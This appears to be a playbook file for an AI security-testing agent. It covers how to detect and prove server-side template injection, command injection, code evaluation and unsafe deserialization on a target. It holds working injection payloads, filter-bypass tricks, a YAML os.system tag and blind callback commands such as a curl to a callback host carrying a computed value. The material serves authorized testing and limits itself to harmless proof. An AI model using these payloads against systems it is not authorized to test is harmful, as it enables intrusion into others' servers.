---
name: playbook-code-execution
description: Test for server-side code execution - template injection (SSTI), OS command injection, expression and code evaluation, unsafe deserialization - and prove it with a computed_marker or oast_callback claim. Use when input reaches a template, a shell, an interpreter or an object decoder.
---

# Server-side code execution

Claim classes: `ssti`, `command_injection`, `code_injection`, `rce`. The work is done when the target computed a value you chose, or called back carrying one, and the claim at the end of this playbook is filed; or when you have recorded why the sink cannot be reached.

## Where to look

- **Templates.** A value that comes back changed, or an error that names an engine (Jinja2, Twig, Freemarker, Velocity, Thymeleaf, ERB, EJS, Pug, Handlebars, Smarty, Mako). Typical sinks: greetings and profile fields, e-mail and PDF templates, error pages, report builders, anything an administrator can customise.
- **Shells.** Features that wrap a program: ping, traceroute and DNS lookup forms, converters (image, PDF, archive, video), backup and export jobs, file names and options handed to a tool, mail settings.
- **Evaluators.** Calculator, filter, sort, rule and formula inputs; Spring SpEL and OGNL (a Java stack trace that shows `%{...}` or `#{...}`); eval-style endpoints in PHP, Node, Python and Ruby.
- **Object decoders.** A parameter or cookie that holds a serialized object: `rO0AB` or `aced0005` (Java), `O:4:"` (PHP), `gAS` (a Python pickle in base64), `AAEAAAD` (.NET), a ViewState without a MAC, YAML with `!!` tags, JSON with `@type` or `$type`.

## Method

1. **Baseline.** Send a harmless value and note where it comes back: body, header, a later page, an e-mail. No reflection at all means the blind path (step 5) from the start.
2. **Template syntax.** Provoke an error with `${{<%[%'"}}%\`, then try arithmetic in each syntax: `{{1337*7331}}`, `${1337*7331}`, `#{1337*7331}`, `<%= 1337*7331 %>`, `{1337*7331}`, `@(1337*7331)`. Use two unusual factors: 49 is in many pages by chance, 9801547 is not. `{{7*'7'}}` gives `7777777` on Jinja2 and `49` on Twig. Braces that come back as typed are not template injection; look at that reflection as script injection instead (playbook-xss).
3. **Shell syntax.** Try each way into a second command: `;`, `|`, `||`, `&&`, `&`, a line break (`%0a`), backticks and `$(...)`. Inside a quoted argument close the quote first. The proof command is arithmetic, not `id`: `$((1337*7331))` in a POSIX shell, `set /a 1337*7331` in cmd.exe, `(1337*7331)` in PowerShell. Where spaces are filtered use `$IFS`, a tab (`%09`) or input redirection (`cat</etc/hostname`).
4. **Evaluators.** Send the bare product first (`1337*7331`), then the language's own form: `T(java.lang.Math).multiplyExact(1337,7331)` for SpEL, `%{1337*7331}` for OGNL, `print(1337*7331)` for PHP. Reach for imports and process calls only after arithmetic has worked.
5. **Blind.** Mint a callback with oast_token and make the target fetch it with the product in the path: `curl CALLBACK_URL/$((1337*7331))`, the same with `wget`, `nslookup $((1337*7331)).CALLBACK_HOST`, or the engine's own HTTP or process call. Read the result with oast_poll. A delay (`sleep 5`) is a lead, never the proof.
6. **Decoders.** Confirm the format first, then look for a text form that carries a command: a YAML tag such as `!!python/object/apply:os.system`, JSON type confusion, a template inside the object. Do not fire public gadget chains one after another at a production system; each is a blind write. Pick the chain that fits the libraries you fingerprinted.
7. **Stop at proof.** Arithmetic or a callback is enough. Read one harmless file (`/etc/hostname`) only when the intent asks for depth. No reverse shell, no writes and no persistence unless the task's constraints allow them.

## What is not this bug

- The product appears because the application does arithmetic on the parameter by design. Change the operator and the form: an evaluator also answers language features, a calculator does not.
- A callback from a URL parameter proves an outbound request only. That is `ssrf` (playbook-ssrf-xxe), not execution, unless the callback carries a value the target computed.
- An answer from a web application firewall, or from a host listed as a possible decoy, says nothing about the application.

## Proof

Send the request that shows the behaviour from the shell or the browser, so the recording proxy stores it. Find it with traffic_search (the host, and body_contains with a value only that request carried), read it with traffic_get and pass its ID as `proof_traffic_id`.

The product is in the response:

```json
{
  "class": "ssti",
  "oracle": "computed_marker",
  "proof_traffic_id": "ID_FROM_TRAFFIC_SEARCH",
  "inject": {
    "find": "%7B%7B1337*7331%7D%7D",
    "template": "%7B%7B${A}*${B}%7D%7D"
  }
}
```

Blind, with a callback that carries the product:

```json
{
  "class": "command_injection",
  "oracle": "oast_callback",
  "proof_traffic_id": "ID_FROM_TRAFFIC_SEARCH",
  "inject": {
    "find": "%3Bcurl+http%3A%2F%2Fcb.example.org%2Ft%2Fk3%2F%24%28%281337*7331%29%29",
    "template": "%3Bcurl+${OAST_URL}/%24%28%28${A}*${B}%29%29"
  },
  "replay_safe": true
}
```

- `inject.find` is the payload exactly as it went on the wire, encoding included, and it occurs once in the request. `inject.template` is the same text with `${A}` and `${B}` where your factors were, and `${OAST_URL}` or `${OAST_HOST}` where your callback address was.
- For `command_injection`, `code_injection` and `rce` a callback claim has to compute: both `${A}` and `${B}` in the template, and their product in the path, host or body of the callback. A bare callback is refuted.
- The server reads a dollar sign followed by a name in braces as a placeholder and rejects one it does not know, in `inject.find` as well. Send `$IFS`, never the form with braces, and keep shell variables in braces out of the payload you record.
- `computed_marker` reads the response of the replayed request only. A value that is rendered later, on another page or in an e-mail, needs the callback form.
- `replay_safe` is required for a request that is not GET, HEAD or OPTIONS. Set it only when sending the request a few more times does no damage.
- A payload inside base64, a binary serialization or a length-prefixed format cannot carry a placeholder. Report that finding without a claim: give the traffic IDs as traffic_refs and say in the evidence what ran.

When the result is refuted or unverifiable, read `proof.reason`, correct the claim and send it with submit_proof. Do not report the finding a second time.
